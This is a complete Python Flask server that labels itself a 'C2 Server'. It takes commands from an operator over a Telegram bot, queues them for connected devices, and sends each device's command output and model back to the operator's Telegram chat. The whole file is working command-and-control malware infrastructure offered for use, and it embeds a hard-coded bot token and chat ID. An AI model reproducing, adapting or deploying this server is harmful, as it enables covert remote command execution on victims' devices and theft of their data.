#!/usr/bin/env python3
from flask import Flask, request, jsonify
import requests
import threading
import time
import queue

BOT_TOKEN = "9271394824:AAEI4ZHAAPsja_A-NKbRyUM7n6N645pQ5n4"
CHAT_ID = "7285086468"
TG_API = f"https://api.telegram.org/bot{BOT_TOKEN}"

app = Flask(__name__)

device_queues = {}
tg_offset = None
queue_lock = threading.Lock()
poll_started = False


def tg_send(text):
    try:
        for i in range(0, len(text), 4000):
            requests.post(f"{TG_API}/sendMessage", data={
                "chat_id": CHAT_ID,
                "text": text[i:i+4000]
            }, timeout=15)
    except Exception as e:
        print(f"[tg_send err] {e}")


def tg_get_updates(offset):
    try:
        r = requests.get(f"{TG_API}/getUpdates", params={
            "timeout": 20,
            "offset": offset
        }, timeout=30)
        data = r.json()
        if data.get("ok"):
            return data.get("result", [])
    except Exception as e:
        print(f"[tg_updates err] {e}")
    return []


def get_device_queue(device_id):
    with queue_lock:
        if device_id not in device_queues:
            device_queues[device_id] = queue.Queue()
        return device_queues[device_id]


def telegram_poll():
    global tg_offset
    tg_send("🟢 C2 Server online (Render)")
    while True:
        try:
            updates = tg_get_updates(tg_offset)
            for upd in updates:
                tg_offset = upd["update_id"] + 1
                msg = upd.get("message", {})
                if str(msg.get("chat", {}).get("id")) != CHAT_ID:
                    continue
                text = msg.get("text", "").strip()
                if not text:
                    continue
                print(f"[tg cmd] {text}")

                if text.startswith("/start"):
                    tg_send("C2 Server ready.\nSend any command — goes to device.")
                    continue

                if text.startswith("/devices"):
                    with queue_lock:
                        devs = list(device_queues.keys())
                    tg_send("Devices: " + (", ".join(devs) if devs else "none"))
                    continue

                if text.startswith("/cmd "):
                    parts = text[5:].split(" ", 1)
                    if len(parts) < 2:
                        tg_send("usage: /cmd <device> <command>")
                        continue
                    dev, cmd = parts
                    get_device_queue(dev).put(cmd)
                    tg_send(f"→ {dev}: {cmd[:80]}")
                    continue

                with queue_lock:
                    devices = list(device_queues.keys())

                if not devices:
                    tg_send(f"⚠️ No device. Queued: {text}")
                    get_device_queue("default").put(text)
                else:
                    for d in devices:
                        device_queues[d].put(text)
                    tg_send(f"→ {len(devices)} device(s): {text[:80]}")

        except Exception as e:
            print(f"[tg loop err] {e}")
        time.sleep(1)


def start_poll_once():
    global poll_started
    if not poll_started:
        poll_started = True
        t = threading.Thread(target=telegram_poll, daemon=True)
        t.start()


@app.before_request
def ensure_poll():
    start_poll_once()


@app.route("/poll", methods=["GET"])
def poll():
    device_id = request.args.get("device", "default")
    q = get_device_queue(device_id)
    cmd = ""
    try:
        c = q.get_nowait()
        if c is not None:
            cmd = str(c)
    except queue.Empty:
        pass
    return jsonify({"cmd": cmd})


@app.route("/result", methods=["POST"])
def result():
    data = request.json or {}
    device_id = data.get("device", "default")
    output = data.get("output", "")
    command = data.get("command", "")
    if command and command != "null":
        tg_send(f"📩 [{device_id}]\n{command}\n---\n{output}")
    return jsonify({"ok": True})


@app.route("/ping", methods=["POST"])
def ping():
    data = request.json or {}
    device_id = data.get("device", "default")
    model = data.get("model", "?")
    with queue_lock:
        is_new = device_id not in device_queues
        if is_new:
            device_queues[device_id] = queue.Queue()
    if is_new:
        tg_send(f"🔌 Device connected: {device_id}\nModel: {model}")
    return jsonify({"ok": True})


@app.route("/health", methods=["GET"])
def health():
    with queue_lock:
        devs = list(device_queues.keys())
    return jsonify({"ok": True, "devices": devs})


start_poll_once()
